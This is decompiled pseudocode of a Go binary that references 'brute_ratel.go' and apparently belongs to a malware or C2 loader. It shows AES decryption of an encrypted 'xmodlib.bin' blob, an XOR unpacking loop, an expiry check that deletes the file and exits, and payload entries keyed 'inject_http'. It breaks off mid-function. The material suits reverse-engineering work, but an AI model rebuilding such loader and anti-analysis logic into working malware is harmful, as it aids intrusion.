  __int64 v33; // [rsp+160h] [rbp+20h]
  unsigned __int64 v34; // [rsp+168h] [rbp+28h]
  unsigned __int64 v35; // [rsp+168h] [rbp+28h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v23[32] <= *(_QWORD *)(v5 + 16) )
  {
    v27 = a1;
    v29 = a2;
    v31 = a3;
    v33 = a4;
    v35 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v27;
    a2 = v29;
    a3 = v31;
    a4 = v33;
    a5 = v35;
  }
  v24 = 0;
  v25 = 0;
  v21 = a5;
  if ( (a2 & 0xF) != 0 )
  {
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
  }
  else
  {
    v26 = a1;
    v34 = a5;
    v32 = a4;
    v30 = a3;
    v28 = a2;
    if ( (a5 & 0xF) != 0 )
      v21 = 16 * ((a5 >> 4) + 1);
    v6 = runtime.makeslice(&RTYPE_uint8, v21, v21);
    *(_QWORD *)&v25 = v21;
    *((_QWORD *)&v25 + 1) = v21;
    v24 = v6;
    v8 = v32;
    v9 = v34;
    for ( i = 0; (__int64)v9 > (__int64)i; i = v14 )
    {
      if ( *(unsigned __int8 *)(v8 + i) >= 0x80u )
      {
        v22 = i;
        v7 = runtime.decoderune(v8, v9, i)._1;
        i = v22;
        v15 = v34 <= v22;
        v8 = v32;
        v9 = v34;
        v14 = v7;
      }
      else
      {
        v14 = i + 1;
        v15 = v9 <= i;
      }
      if ( v15 )
        runtime.panicIndex(i, v7, v9);
      if ( i >= (unsigned __int64)v25 )
        runtime.panicIndex(i, v7, v25);
      *(_BYTE *)(v24 + i) = *(_BYTE *)(v8 + i);
    }
    memset(v23, 0, sizeof(v23));
    main.KeyExpansion(v24, v25, *((__int64 *)&v25 + 1), (__int64)v23, 0xB0u, 176);
    v17 = v30;
    v18 = v26;
    v19 = v28;
    v20 = 0;
    while ( (__int64)v19 > (__int64)v20 )
    {
      if ( v19 < v20 )
        runtime.panicSliceB(v20, v16);
      v20 += 16LL;
      v16 = v28;
      v17 = v30;
      v18 = v26;
      v19 = v28;
    }
    result._0 = v18;
    result._1 = v19;
    result._2 = v17;
  }
  return result;
}


/* ---- main.main.func5  @ ./brute_ratel.go:1693  ---- */
// main.main.func5
_3__QWORDs __golang main.main.func5(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4, unsigned __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rax
  unsigned __int64 v7; // rbx
  __int64 v8; // rdx
  unsigned __int64 v9; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v11; // r9
  bool v12; // cc
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  __int64 v15; // r9
  unsigned __int64 v16; // r10
  unsigned __int64 v17; // rax
  __int64 v21; // [rsp+58h] [rbp-E8h]
  unsigned __int64 v22; // [rsp+60h] [rbp-E0h]
  unsigned __int64 v23; // [rsp+68h] [rbp-D8h]
  _BYTE v24[176]; // [rsp+70h] [rbp-D0h] BYREF
  __int64 v25; // [rsp+120h] [rbp-20h]
  __int128 v26; // [rsp+128h] [rbp-18h]
  __int64 v27; // [rsp+148h] [rbp+8h]
  __int64 v28; // [rsp+148h] [rbp+8h]
  unsigned __int64 v29; // [rsp+150h] [rbp+10h]
  unsigned __int64 v30; // [rsp+150h] [rbp+10h]
  __int64 v31; // [rsp+158h] [rbp+18h]
  __int64 v32; // [rsp+158h] [rbp+18h]
  __int64 v33; // [rsp+160h] [rbp+20h]
  __int64 v34; // [rsp+160h] [rbp+20h]
  unsigned __int64 v35; // [rsp+168h] [rbp+28h]
  unsigned __int64 v36; // [rsp+168h] [rbp+28h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v24[32] <= *(_QWORD *)(v5 + 16) )
  {
    v28 = a1;
    v30 = a2;
    v32 = a3;
    v34 = a4;
    v36 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v28;
    a2 = v30;
    a3 = v32;
    a4 = v34;
    a5 = v36;
  }
  v29 = a2;
  v27 = a1;
  v33 = a4;
  v35 = a5;
  v31 = a3;
  v25 = 0;
  v26 = 0;
  v21 = a5;
  if ( (a5 & 0xF) != 0 )
    v21 = 16 * ((a5 >> 4) + 1);
  v6 = runtime.makeslice(&RTYPE_uint8, v21, v21);
  *(_QWORD *)&v26 = v21;
  *((_QWORD *)&v26 + 1) = v21;
  v25 = v6;
  v8 = v33;
  v9 = v35;
  for ( i = 0; (__int64)v9 > (__int64)i; i = v11 )
  {
    if ( *(unsigned __int8 *)(v8 + i) >= 0x80u )
    {
      v22 = i;
      v7 = runtime.decoderune(v8, v9, i)._1;
      i = v22;
      v12 = v35 <= v22;
      v8 = v33;
      v9 = v35;
      v11 = v7;
    }
    else
    {
      v11 = i + 1;
      v12 = v9 <= i;
    }
    if ( v12 )
      runtime.panicIndex(i, v7, v9);
    if ( i >= (unsigned __int64)v26 )
      runtime.panicIndex(i, v7, v26);
    *(_BYTE *)(v25 + i) = *(_BYTE *)(v8 + i);
  }
  memset(v24, 0, sizeof(v24));
  main.KeyExpansion(v25, v26, *((__int64 *)&v26 + 1), (__int64)v24, 0xB0u, 176);
  v14 = v31;
  v15 = v27;
  v16 = v29;
  v17 = 0;
  while ( (__int64)v16 > (__int64)v17 )
  {
    if ( v16 < v17 )
      runtime.panicSliceB(v17, v13);
    v23 = v17;
    main.decryptmsg(
      v15 + (v17 & ((__int64)(v17 - v14) >> 63)),
      v16 - v17,
      v14 - v17,
      v25,
      v26,
      *((__int64 *)&v26 + 1),
      (__int64)v24,
      0xB0u,
      176);
    v17 = v23 + 16;
    v13 = v29;
    v14 = v31;
    v15 = v27;
    v16 = v29;
  }
  result._0 = v15;
  result._1 = v16;
  result._2 = v14;
  return result;
}


/* ---- main.main.func6  @ ./brute_ratel.go:1713  ---- */
// main.main.func6
_3__QWORDs __golang main.main.func6(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4)
{
  __int64 v4; // r14
  __int64 v5; // rax
  unsigned __int64 v6; // rbx
  __int64 v7; // rdx
  unsigned __int64 v8; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v10; // rdi
  bool v11; // cc
  __int64 v12; // rax
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  unsigned __int64 v15; // rsi
  unsigned __int64 j; // rax
  unsigned __int64 v17; // r9
  bool v18; // cc
  __int64 v19; // rbx
  unsigned __int64 k; // rax
  __int64 v24; // [rsp+58h] [rbp-110h]
  __int64 v25; // [rsp+60h] [rbp-108h]
  unsigned __int64 v26; // [rsp+68h] [rbp-100h]
  unsigned __int64 v27; // [rsp+70h] [rbp-F8h]
  unsigned __int64 v28; // [rsp+78h] [rbp-F0h]
  _BYTE v29[176]; // [rsp+80h] [rbp-E8h] BYREF
  __int64 v30; // [rsp+130h] [rbp-38h]
  __int128 v31; // [rsp+138h] [rbp-30h]
  __int64 v32; // [rsp+148h] [rbp-20h]
  __int128 v33; // [rsp+150h] [rbp-18h]
  __int64 v34; // [rsp+170h] [rbp+8h]
  __int64 v35; // [rsp+170h] [rbp+8h]
  unsigned __int64 v36; // [rsp+178h] [rbp+10h]
  unsigned __int64 v37; // [rsp+178h] [rbp+10h]
  __int64 v38; // [rsp+180h] [rbp+18h]
  __int64 v39; // [rsp+180h] [rbp+18h]
  unsigned __int64 v40; // [rsp+188h] [rbp+20h]
  __int64 v41; // [rsp+188h] [rbp+20h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v29[16] <= *(_QWORD *)(v4 + 16) )
  {
    v35 = a1;
    v37 = a2;
    v39 = a3;
    v41 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v35;
    a2 = v37;
    a3 = v39;
    a4 = v41;
  }
  v40 = a4;
  v38 = a3;
  v36 = a2;
  v34 = a1;
  v30 = 0;
  v31 = 0;
  v32 = 0;
  v33 = 0;
  v24 = a2;
  v25 = a4;
  if ( (a2 & 0xF) != 0 )
    v24 = 16 * ((a2 >> 4) + 1);
  v5 = runtime.makeslice(&RTYPE_uint8, v24, v24);
  *(_QWORD *)&v31 = v24;
  *((_QWORD *)&v31 + 1) = v24;
  v30 = v5;
  v7 = v34;
  v8 = v36;
  for ( i = 0; (__int64)v8 > (__int64)i; i = v10 )
  {
    if ( *(unsigned __int8 *)(v7 + i) >= 0x80u )
    {
      v27 = i;
      v6 = runtime.decoderune(v7, v8, i)._1;
      i = v27;
      v11 = v36 <= v27;
      v7 = v34;
      v8 = v36;
      v10 = v6;
    }
    else
    {
      v10 = i + 1;
      v11 = v8 <= i;
    }
    if ( v11 )
      runtime.panicIndex(i, v6, v8);
    if ( i >= (unsigned __int64)v31 )
      runtime.panicIndex(i, v6, v31);
    *(_BYTE *)(v30 + i) = *(_BYTE *)(v7 + i);
  }
  if ( (v25 & 0xF) != 0 )
    v25 = 16 * (v25 / 16 + 1);
  v12 = runtime.makeslice(&RTYPE_uint8, v25, v25);
  *(_QWORD *)&v33 = v25;
  *((_QWORD *)&v33 + 1) = v25;
  v32 = v12;
  v14 = v38;
  v15 = v40;
  for ( j = 0; (__int64)v15 > (__int64)j; j = v17 )
  {
    if ( *(unsigned __int8 *)(v14 + j) >= 0x80u )
    {
      v26 = j;
      v13 = runtime.decoderune(v14, v15, j)._1;
      j = v26;
      v18 = v40 <= v26;
      v14 = v38;
      v15 = v40;
      v17 = v13;
    }
    else
    {
      v17 = j + 1;
      v18 = v15 <= j;
    }
    if ( v18 )
      runtime.panicIndex(j, v13, v15);
    if ( j >= (unsigned __int64)v33 )
      runtime.panicIndex(j, v13, v33);
    *(_BYTE *)(v32 + j) = *(_BYTE *)(v14 + j);
  }
  memset(v29, 0, sizeof(v29));
  main.KeyExpansion(v32, v33, *((__int64 *)&v33 + 1), (__int64)v29, 0xB0u, 176);
  for ( k = 0; v24 > (__int64)k; k = v28 + 16 )
  {
    if ( k > (unsigned __int64)v31 )
      runtime.panicSliceB(k, v19);
    v28 = k;
    main.encryptmsg(
      (k & ((__int64)(k - *((_QWORD *)&v31 + 1)) >> 63)) + v30,
      v31 - k,
      *((_QWORD *)&v31 + 1) - k,
      v32,
      v33,
      *((__int64 *)&v33 + 1),
      (__int64)v29,
      0xB0u,
      176);
  }
  result._0 = v30;
  result._2 = *((_QWORD *)&v31 + 1);
  result._1 = v31;
  return result;
}


/* ---- main.main.func9  @ ./brute_ratel.go:1796  ---- */


/* ---- main.main.func10  @ ./brute_ratel.go:1845  ---- */


/* ---- main.main.func11  @ ./brute_ratel.go:1866  ---- */


/* ---- main.main.func7  @ ./brute_ratel.go:1884  ---- */
// main.main.func7
void **__golang main.main.func7(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rcx
  __int64 v7; // rdx
  __int64 v8; // r9
  bool v9; // cf
  __int64 v10; // rsi
  unsigned __int64 v11; // rbx
  __int64 v12; // rcx
  __int64 v13; // r10
  char *v14; // r8
  __int64 v15; // r11
  __int64 v16; // rcx
  __int64 v17; // r13
  __int64 v18; // r10
  __int64 v19; // rdx
  __int64 v20; // rdx
  __int64 v21; // rdx
  __int64 v22; // rbx
  __int64 v23; // rdx
  __int64 v24; // rdx
  __int64 v25; // rdx
  __int64 v26; // rax
  __int64 v27; // rbx
  __int64 v28; // rdi
  int64 ext; // rsi
  char *v30; // rsi
  __int64 v31; // rax
  unsigned __int64 v32; // rcx
  unsigned __int64 v33; // r10
  _QWORD *v34; // rax
  void **v35; // rax
  __int64 v36; // rbx
  unsigned __int64 v37; // rsi
  void *v38; // r8
  void **v39; // r11
  unsigned __int64 v40; // rcx
  _QWORD *v41; // rax
  void **v42; // rax
  __int64 v43; // rbx
  char *v44; // rsi
  void **v45; // r11
  unsigned __int64 v46; // rcx
  _QWORD *v47; // rax
  void **v48; // rax
  __int64 v49; // rbx
  unsigned __int64 v50; // rsi
  __int64 v51; // rdx
  char *v52; // rsi
  void **v53; // r11
  unsigned __int64 v54; // rcx
  _QWORD *v55; // rax
  void **v56; // rax
  __int64 v57; // rbx
  char *v58; // rsi
  void **v59; // r11
  unsigned __int64 v60; // rcx
  _QWORD *v61; // rax
  void **v62; // rax
  __int64 v63; // rbx
  unsigned __int64 v64; // rsi
  __int64 v65; // rdx
  char *v66; // rsi
  void **v67; // r11
  unsigned __int64 v68; // rcx
  _QWORD *v69; // rax
  void **v70; // rax
  __int64 v71; // rbx
  char *v72; // rsi
  void **v73; // r11
  unsigned __int64 v74; // rcx
  _QWORD *v75; // rax
  void **v76; // rax
  __int64 v77; // rbx
  unsigned __int64 v78; // rsi
  __int64 v79; // rdx
  char *v80; // rsi
  void **v81; // r11
  unsigned __int64 v82; // rcx
  _QWORD *v83; // rax
  void **v84; // rax
  __int64 v85; // rbx
  char *v86; // rsi
  void **v87; // r11
  unsigned __int64 v88; // rcx
  _QWORD *v89; // rax
  void **v90; // rax
  __int64 v91; // rbx
  unsigned __int64 v92; // rsi
  __int64 v93; // rdx
  char *v94; // rsi
  void **v95; // r11
  unsigned __int64 v96; // rcx
  _QWORD *v97; // rax
  void **v98; // rax
  __int64 v99; // rbx
  char *v100; // rsi
  void **v101; // r11
  unsigned __int64 v102; // rcx
  _QWORD *v103; // rax
  void **v104; // rax
  __int64 v105; // rbx
  unsigned __int64 v106; // rsi
  __int64 v107; // rdx
  char *v108; // rsi
  void **v109; // r11
  unsigned __int64 v110; // rcx
  _QWORD *v111; // rax
  void **v112; // rax
  __int64 v113; // rbx
  char *v114; // rsi
  void **v115; // r11
  unsigned __int64 v116; // rcx
  _QWORD *v117; // rax
  void **v118; // rax
  __int64 v119; // rbx
  unsigned __int64 v120; // rsi
  __int64 v121; // rdx
  char *v122; // rsi
  void **v123; // r11
  unsigned __int64 v124; // rcx
  _QWORD *v125; // rax
  void **v126; // rax
  __int64 v127; // rbx
  char *v128; // rsi
  void **v129; // r11
  unsigned __int64 v130; // rcx
  _QWORD *v131; // rax
  void **v132; // rax
  __int64 v133; // rbx
  unsigned __int64 v134; // rsi
  __int64 v135; // rdx
  char *v136; // rsi
  void **v137; // r11
  unsigned __int64 v138; // rcx
  _QWORD *v139; // rax
  void **v140; // rax
  __int64 v141; // rbx
  char *v142; // rsi
  void **v143; // r11
  unsigned __int64 v144; // rcx
  _QWORD *v145; // rax
  void **v146; // rax
  __int64 v147; // rbx
  unsigned __int64 v148; // rsi
  __int64 v149; // rdx
  char *v150; // rsi
  void **v151; // r11
  unsigned __int64 v152; // rcx
  _QWORD *v153; // rax
  void **v154; // rax
  __int64 v155; // rbx
  char *v156; // rsi
  void **v157; // r11
  unsigned __int64 v158; // rcx
  _QWORD *v159; // rax
  void **v160; // rax
  __int64 v161; // rbx
  unsigned __int64 v162; // rsi
  __int64 v163; // rdx
  char *v164; // rsi
  void **v165; // r11
  unsigned __int64 v166; // rcx
  _QWORD *v167; // rax
  void **v168; // rax
  __int64 v169; // rbx
  char *v170; // rsi
  void **v171; // r11
  unsigned __int64 v172; // rcx
  _QWORD *v173; // rax
  void **v174; // rax
  __int64 v175; // rbx
  unsigned __int64 v176; // rsi
  __int64 v177; // rdx
  char *v178; // rsi
  void **v179; // r11
  unsigned __int64 v180; // rcx
  _QWORD *v181; // rax
  void **v182; // rax
  __int64 v183; // rbx
  char *v184; // rsi
  void **v185; // r11
  unsigned __int64 v186; // rcx
  _QWORD *v187; // rax
  void **v188; // rax
  __int64 v189; // rbx
  unsigned __int64 v190; // rsi
  __int64 v191; // rdx
  char *v192; // rsi
  void **v193; // r11
  unsigned __int64 v194; // rcx
  _QWORD *v195; // rax
  void **v196; // rax
  __int64 v197; // rbx
  char *v198; // rsi
  void **v199; // r11
  unsigned __int64 v200; // rcx
  _QWORD *v201; // rax
  void **v202; // rax
  __int64 v203; // rbx
  unsigned __int64 v204; // rsi
  __int64 v205; // rdx
  char *v206; // rsi
  void **v207; // r11
  unsigned __int64 v208; // rcx
  _QWORD *v209; // rax
  void **v210; // rax
  __int64 v211; // rbx
  char *v212; // rsi
  void **v213; // r11
  unsigned __int64 v214; // rcx
  _QWORD *v215; // rax
  void **v216; // rax
  __int64 v217; // rbx
  unsigned __int64 v218; // rsi
  __int64 v219; // rdx
  char *v220; // rsi
  void **v221; // r11
  unsigned __int64 v222; // rcx
  _QWORD *v223; // rax
  void **v224; // rax
  __int64 v225; // rbx
  char *v226; // rsi
  void **v227; // r11
  unsigned __int64 v228; // rcx
  _QWORD *v229; // rax
  void **v230; // rax
  __int64 v231; // rbx
  unsigned __int64 v232; // rsi
  __int64 v233; // rdx
  char *v234; // rsi
  void **v235; // r11
  unsigned __int64 v236; // rcx
  _QWORD *v237; // rax
  void **v238; // rax
  __int64 v239; // rbx
  char *v240; // rsi
  void **v241; // r11
  unsigned __int64 v242; // rcx
  _QWORD *v243; // rax
  void **v244; // rax
  __int64 v245; // rbx
  unsigned __int64 v246; // rsi
  __int64 v247; // rdx
  char *v248; // rsi
  void **v249; // r11
  unsigned __int64 v250; // rcx
  _QWORD *v251; // rax
  void **v252; // rax
  __int64 v253; // rbx
  char *v254; // rsi
  void **v255; // r11
  unsigned __int64 v256; // rcx
  _QWORD *v257; // rax
  void **v258; // rax
  __int64 v259; // rbx
  unsigned __int64 v260; // rsi
  __int64 v261; // rdx
  char *v262; // rsi
  void **v263; // r11
  unsigned __int64 v264; // rcx
  _QWORD *v265; // rax
  void **v266; // rax
  __int64 v267; // rbx
  char *v268; // rsi
  void **v269; // r11
  unsigned __int64 v270; // rcx
  _QWORD *v271; // rax
  void **v272; // rax
  __int64 v273; // rbx
  unsigned __int64 v274; // rsi
  __int64 v275; // rdx
  char *v276; // rsi
  void **v277; // r11
  unsigned __int64 v278; // rcx
  _QWORD *v279; // rax
  void **v280; // rax
  __int64 v281; // rbx
  char *v282; // rsi
  void **v283; // r11
  unsigned __int64 v284; // rcx
  _QWORD *v285; // rax
  void **v286; // rax
  __int64 v287; // rbx
  unsigned __int64 v288; // rsi
  __int64 v289; // rdx
  char *v290; // rsi
  void **v291; // r11
  unsigned __int64 v292; // rcx
  _QWORD *v293; // rax
  void **result; // rax
  char *v295; // rdx
  void **v296; // r11
  char *v297; // rax
  __int64 v298; // rbx
  __int64 v299; // rcx
  unsigned __int64 v300; // rbx
  void *tab; // rax
  unsigned __int64 v302; // rbx
  char *v303; // rax
  __int64 v304; // rbx
  __int64 v305; // [rsp+8h] [rbp-1A0h]
  unsigned __int64 v306; // [rsp+20h] [rbp-188h]
  unsigned __int64 v307; // [rsp+20h] [rbp-188h]
  unsigned __int64 v308; // [rsp+20h] [rbp-188h]
  unsigned __int64 v309; // [rsp+20h] [rbp-188h]
  unsigned __int64 v310; // [rsp+20h] [rbp-188h]
  unsigned __int64 v311; // [rsp+20h] [rbp-188h]
  unsigned __int64 v312; // [rsp+20h] [rbp-188h]
  unsigned __int64 v313; // [rsp+20h] [rbp-188h]
  unsigned __int64 v314; // [rsp+20h] [rbp-188h]
  unsigned __int64 v315; // [rsp+20h] [rbp-188h]
  unsigned __int64 v316; // [rsp+20h] [rbp-188h]
  unsigned __int64 v317; // [rsp+20h] [rbp-188h]
  unsigned __int64 v318; // [rsp+20h] [rbp-188h]
  unsigned __int64 v319; // [rsp+20h] [rbp-188h]
  unsigned __int64 v320; // [rsp+20h] [rbp-188h]
  unsigned __int64 v321; // [rsp+20h] [rbp-188h]
  unsigned __int64 v322; // [rsp+20h] [rbp-188h]
  unsigned __int64 v323; // [rsp+20h] [rbp-188h]
  unsigned __int64 v324; // [rsp+20h] [rbp-188h]
  unsigned __int64 v325; // [rsp+28h] [rbp-180h]
  __int64 v326; // [rsp+28h] [rbp-180h]
  __int64 v327; // [rsp+40h] [rbp-168h]
  __int64 v328; // [rsp+48h] [rbp-160h] BYREF
  __int64 v329; // [rsp+50h] [rbp-158h]
  __int64 v330; // [rsp+58h] [rbp-150h]
  __int64 v331; // [rsp+60h] [rbp-148h]
  unsigned __int64 v332; // [rsp+68h] [rbp-140h]
  __int64 v333; // [rsp+70h] [rbp-138h]
  unsigned __int64 v334; // [rsp+78h] [rbp-130h]
  `[]uint8` v335; // [rsp+81h] [rbp-127h] BYREF
  char v336[32]; // [rsp+B0h] [rbp-F8h] BYREF
  char v337[32]; // [rsp+D0h] [rbp-D8h] BYREF
  char v338[32]; // [rsp+F0h] [rbp-B8h] BYREF
  char v339[32]; // [rsp+110h] [rbp-98h] BYREF
  char *v340; // [rsp+130h] [rbp-78h]
  __int64 v341; // [rsp+138h] [rbp-70h]
  __int64 v342; // [rsp+140h] [rbp-68h]
  __int64 v343; // [rsp+148h] [rbp-60h]
  __int64 v344; // [rsp+150h] [rbp-58h]
  char *v345; // [rsp+158h] [rbp-50h]
  __int64 v346; // [rsp+160h] [rbp-48h]
  __int64 v347; // [rsp+168h] [rbp-40h]
  _3__QWORDs v348; // [rsp+170h] [rbp-38h]
  time.Time v349; // [rsp+188h] [rbp-20h] BYREF
  __int64 v350; // [rsp+1B0h] [rbp+8h]
  __int64 v351; // [rsp+1B0h] [rbp+8h]
  __int64 v352; // [rsp+1B8h] [rbp+10h]
  __int64 v353; // [rsp+1B8h] [rbp+10h]
  __int64 v354; // [rsp+1C0h] [rbp+18h]
  __int64 v355; // [rsp+1C0h] [rbp+18h]
  __int64 v356; // [rsp+1C8h] [rbp+20h]
  __int64 v357; // [rsp+1C8h] [rbp+20h]
  __int64 v358; // [rsp+1D0h] [rbp+28h]
  __int64 v359; // [rsp+1D0h] [rbp+28h]
  _2__QWORDs v360; // 0:kr00_16.16
  _2__QWORDs v361; // 0:kr10_16.16
  _2__QWORDs v362; // 0:kr60_16.16
  _2__QWORDs v363; // 0:kr70_16.16
  _2__QWORDs v364; // 0:krE0_16.16
  _2__QWORDs v365; // 0:kr130_16.16
  _2__QWORDs v366; // 0:kr140_16.16
  _2__QWORDs v367; // 0:kr1A0_16.16
  _2__QWORDs v368; // 0:kr1B0_16.16
  _3__QWORDs v369; // 0:kr48_24.24
  _3__QWORDs v370; // 0:krA8_24.24
  _3__QWORDs v371; // 0:krC0_24.24
  _3__QWORDs v372; // 0:kr100_24.24
  _3__QWORDs v373; // 0:kr160_24.24
  _3__QWORDs v374; // 0:kr1C0_24.24
  _3__QWORDs v375; // 0:kr1E8_24.24
  _3__QWORDs v376; // 0:kr200_24.24
  _3__QWORDs v377; // 0:kr228_24.24
  _5__QWORDs File; // 0:kr20_40.40
  `[]uint8` v379; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&v328 <= *(_QWORD *)(v5 + 16) )
  {
    v351 = a1;
    v353 = a2;
    v355 = a3;
    v357 = a4;
    v359 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v351;
    a2 = v353;
    a3 = v355;
    a4 = v357;
    a5 = v359;
  }
  v358 = a5;
  v356 = a4;
  v354 = a3;
  v352 = a2;
  v350 = a1;
  File = os.ReadFile("xmodlib.bin", 11, a3, a4, a5);
  v297 = (char *)File._0;
  v298 = File._1;
  v299 = File._2;
  if ( File._3 != 0 )
  {
    v340 = (char *)File._0;
    os.Exit(0);
    v297 = v340;
    v299 = File._2;
    v298 = File._1;
  }
  v367 = main.main.func7.1(v297, v298, v299, v350, v352, v354);
  v303 = (char *)v367._0;
  v304 = v367._1;
  v340 = (char *)v367._0;
  memset(&v349, 0, sizeof(v349));
  v7 = qword_B228C8
     + qword_B228C0
     + qword_B228B8
     + qword_B228B0
     + qword_B228A8
     + qword_B228A0
     + qword_B22898
     + qword_B22890
     + qword_B22888
     + qword_B22880
     + qword_B22878
     + qword_B22870
     + qword_B22868
     + qword_B22860
     + qword_B22858
     + qword_B22850
     + qword_B22848
     + qword_B22840
     + qword_B22838
     + qword_B22830
     + qword_B22828
     + qword_B22820
     + qword_B22818
     + qword_B22810
     + qword_B22808
     + qword_B22800
     + qword_B227F8
     + qword_B227F0
     + qword_B227E8
     + qword_B227E0
     + qword_B227D8
     + qword_B227D0
     + qword_B227C8
     + qword_B227C0
     + qword_B227B8
     + qword_B227B0
     + qword_B227A0
     + qword_B227A8;
  v334 = v7;
  v8 = v7 + 16;
  v325 = v7 + 16;
  v9 = v367._1 < (unsigned __int64)(v7 + 16);
  if ( v367._1 < v7 + 16 )
  {
    v305 = v6;
    os.Exit(0);
    v9 = v367._1 < v325;
    v303 = v340;
    v6 = v305;
    v7 = v334;
    v304 = v367._1;
    v8 = v325;
  }
  if ( v9 )
    runtime.panicSliceB(v8, v304);
  v10 = v304;
  v11 = v304 - v7;
  v12 = v6 - v7;
  v13 = v12 - 16;
  v14 = &v303[v8 & ((16 - v12) >> 63)];
  if ( v11 == 16 )
  {
    v333 = v12;
    v332 = 16;
    v331 = v12 - 16;
    v345 = &v303[v8 & ((16 - v12) >> 63)];
    os.Exit(0);
    v303 = v340;
    v12 = v333;
    v7 = v334;
    v11 = v332;
    v10 = v367._1;
    v14 = v345;
    v8 = v325;
    v13 = v331;
  }
  v15 = ((_DWORD)v11 - 16) & 0xF;
  if ( (((_DWORD)v11 - 16) & 0xF) != 0 )
  {
    v16 = v12 - v15;
    v17 = v16 - 16;
    v14 += (unsigned __int8)((16 - v16) >> 63) & (unsigned __int8)(v11 - 16) & 0xF;
    v18 = v11 - v15 - 16;
    v8 = v7 + v15 + 16;
  }
  else
  {
    v17 = v13;
    v18 = v11 - 16;
  }
  v326 = v8;
  v328 = v18;
  v329 = v17;
  v345 = v14;
  v347 = runtime.makeslicecopy(&RTYPE_uint8, v8, v10, v303);
  v360 = runtime.slicebytetostring(v339, off_B4FA90, qword_B4FA98);
  v368 = main.main.func7.2(v345, v328, v329, v360._0, v360._1);
  v343 = v368._0;
  v361 = runtime.slicebytetostring(0, v368._0, v368._1);
  v369 = strings.genSplit(v361._0, v361._1, &unk_90EFD8, 1, 0, -1);
  if ( v369._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  v344 = *(_QWORD *)v369._0;
  v327 = *(_QWORD *)(v369._0 + 8LL);
  v362 = runtime.slicebytetostring(0, v343, v368._1);
  v342 = v362._0;
  v363 = runtime.concatstring2(v338, v344, v327, &unk_90EFD8, 1);
  v300 = strings.genSplit(v342, v362._1, v363._0, v363._1, 0, -1)._1;
  if ( v300 <= 1 )
    runtime.panicIndex(1, v300, v300);
  v370 = runtime.stringtoslicebyte(v337);
  v371 = bytes.Trim(v370._0, v370._1, v370._2, &unk_910A88, 1);
  v364 = runtime.slicebytetostring(v336, v371._0, v371._1);
  v374 = main.main.func7.3(v364._0, v364._1, v356, v358);
  v372 = bytes.Trim(v374._0, v374._1, v374._2, &unk_910A88, 1);
  `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v372._0, v372._1, v372._2);
  strings.Replace(1, &unk_90F028, v19, L"+", 1, -1);
  strings.Replace(1, &unk_90EFD8, v20, L"/", 1, -1);
  v346 = strings.Replace(1, L"+", v21, &unk_90F0B8, 1, -1);
  v330 = v22;
  v375 = main.main.func7.4(v344, v327, v356, v358);
  `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v375._0, v375._1, v375._2);
  strings.Replace(1, &unk_90F028, v23, L"+", 1, -1);
  strings.Replace(1, &unk_90EFD8, v24, L"/", 1, -1);
  v26 = strings.Replace(1, L"+", v25, &unk_90F0B8, 1, -1);
  v365 = runtime.concatstring3((char *)&v335.len + 7, v26, v27, &unk_90F130, 1, v346, v330);
  v376 = main.main.func7.5(v365._0, v365._1, v356, v358);
  v366 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v376._0, v376._1, v376._2);
  v377 = main.main.func7.6(v347, v326, v326, v366._0, v366._1);
  v341 = v377._0;
  v335.array = nullptr;
  *(uint8 **)((char *)&v335.array + 7) = nullptr;
  v28 = 15;
  if ( (__int64)v377._1 < 15 )
    v28 = v377._1;
  if ( (`[]uint8` *)v377._0 != &v335 )
    runtime.memmove(&v335, v377._0, v28);
  v379.array = (uint8 *)&v335;
  v379.len = 15;
  v379.cap = 15;
  tab = `time.(*Time).UnmarshalBinary`(&v349, v379).tab;
  if ( tab != nullptr )
    tab = (void *)os.Exit(0);
  v373 = time.Now(tab);
  v302 = v373._1;
  v348 = v373;
  if ( v373._0 < 0 )
    v302 = ((unsigned __int64)(2LL * v373._0) >> 31) + 0xDD7B17F80LL;
  if ( (v349.wall & 0x8000000000000000LL) == 0LL )
    ext = v349.ext;
  else
    ext = ((2 * v349.wall) >> 31) + 0xDD7B17F80LL;
  if ( (__int64)(v302 - 0xE7791F700LL) > ext - 0xE777E3080LL )
  {
    os.Remove("xmodlib.bin", 11);
    os.Exit(0);
  }
  if ( v377._1 < 0x10u )
    runtime.panicSliceB(16, v302);
  v30 = (char *)(v341 + (((16LL - v377._2) >> 63) & 0x10));
  v31 = 0;
  v32 = 0;
  while ( v31 < v377._1 - 16LL )
  {
    if ( v32 >= qword_B4FB58 )
      runtime.panicIndex(v32, v302, qword_B4FB58);
    v30[v31] ^= *((_BYTE *)off_B4FB50 + v32);
    v33 = v32 + 1;
    if ( v32 == 7 )
      v33 = 0;
    ++v31;
    v32 = v33;
  }
  if ( qword_B227A0 > (unsigned __int64)(v377._2 - 16LL) )
    runtime.panicSliceAcap(v31, v302, qword_B227A0);
  v334 = v377._2 - 16LL;
  v340 = v30;
  v306 = qword_B227A0;
  v34 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "inject_http", 11);
  v35 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v34, &unk_84C11D, 3);
  v35[1] = (void *)v306;
  v37 = v334;
  v35[2] = (void *)v334;
  if ( dword_B89DB0 != 0 )
  {
    v39 = runtime.gcWriteBarrier2();
    v38 = v340;
    *v39 = v340;
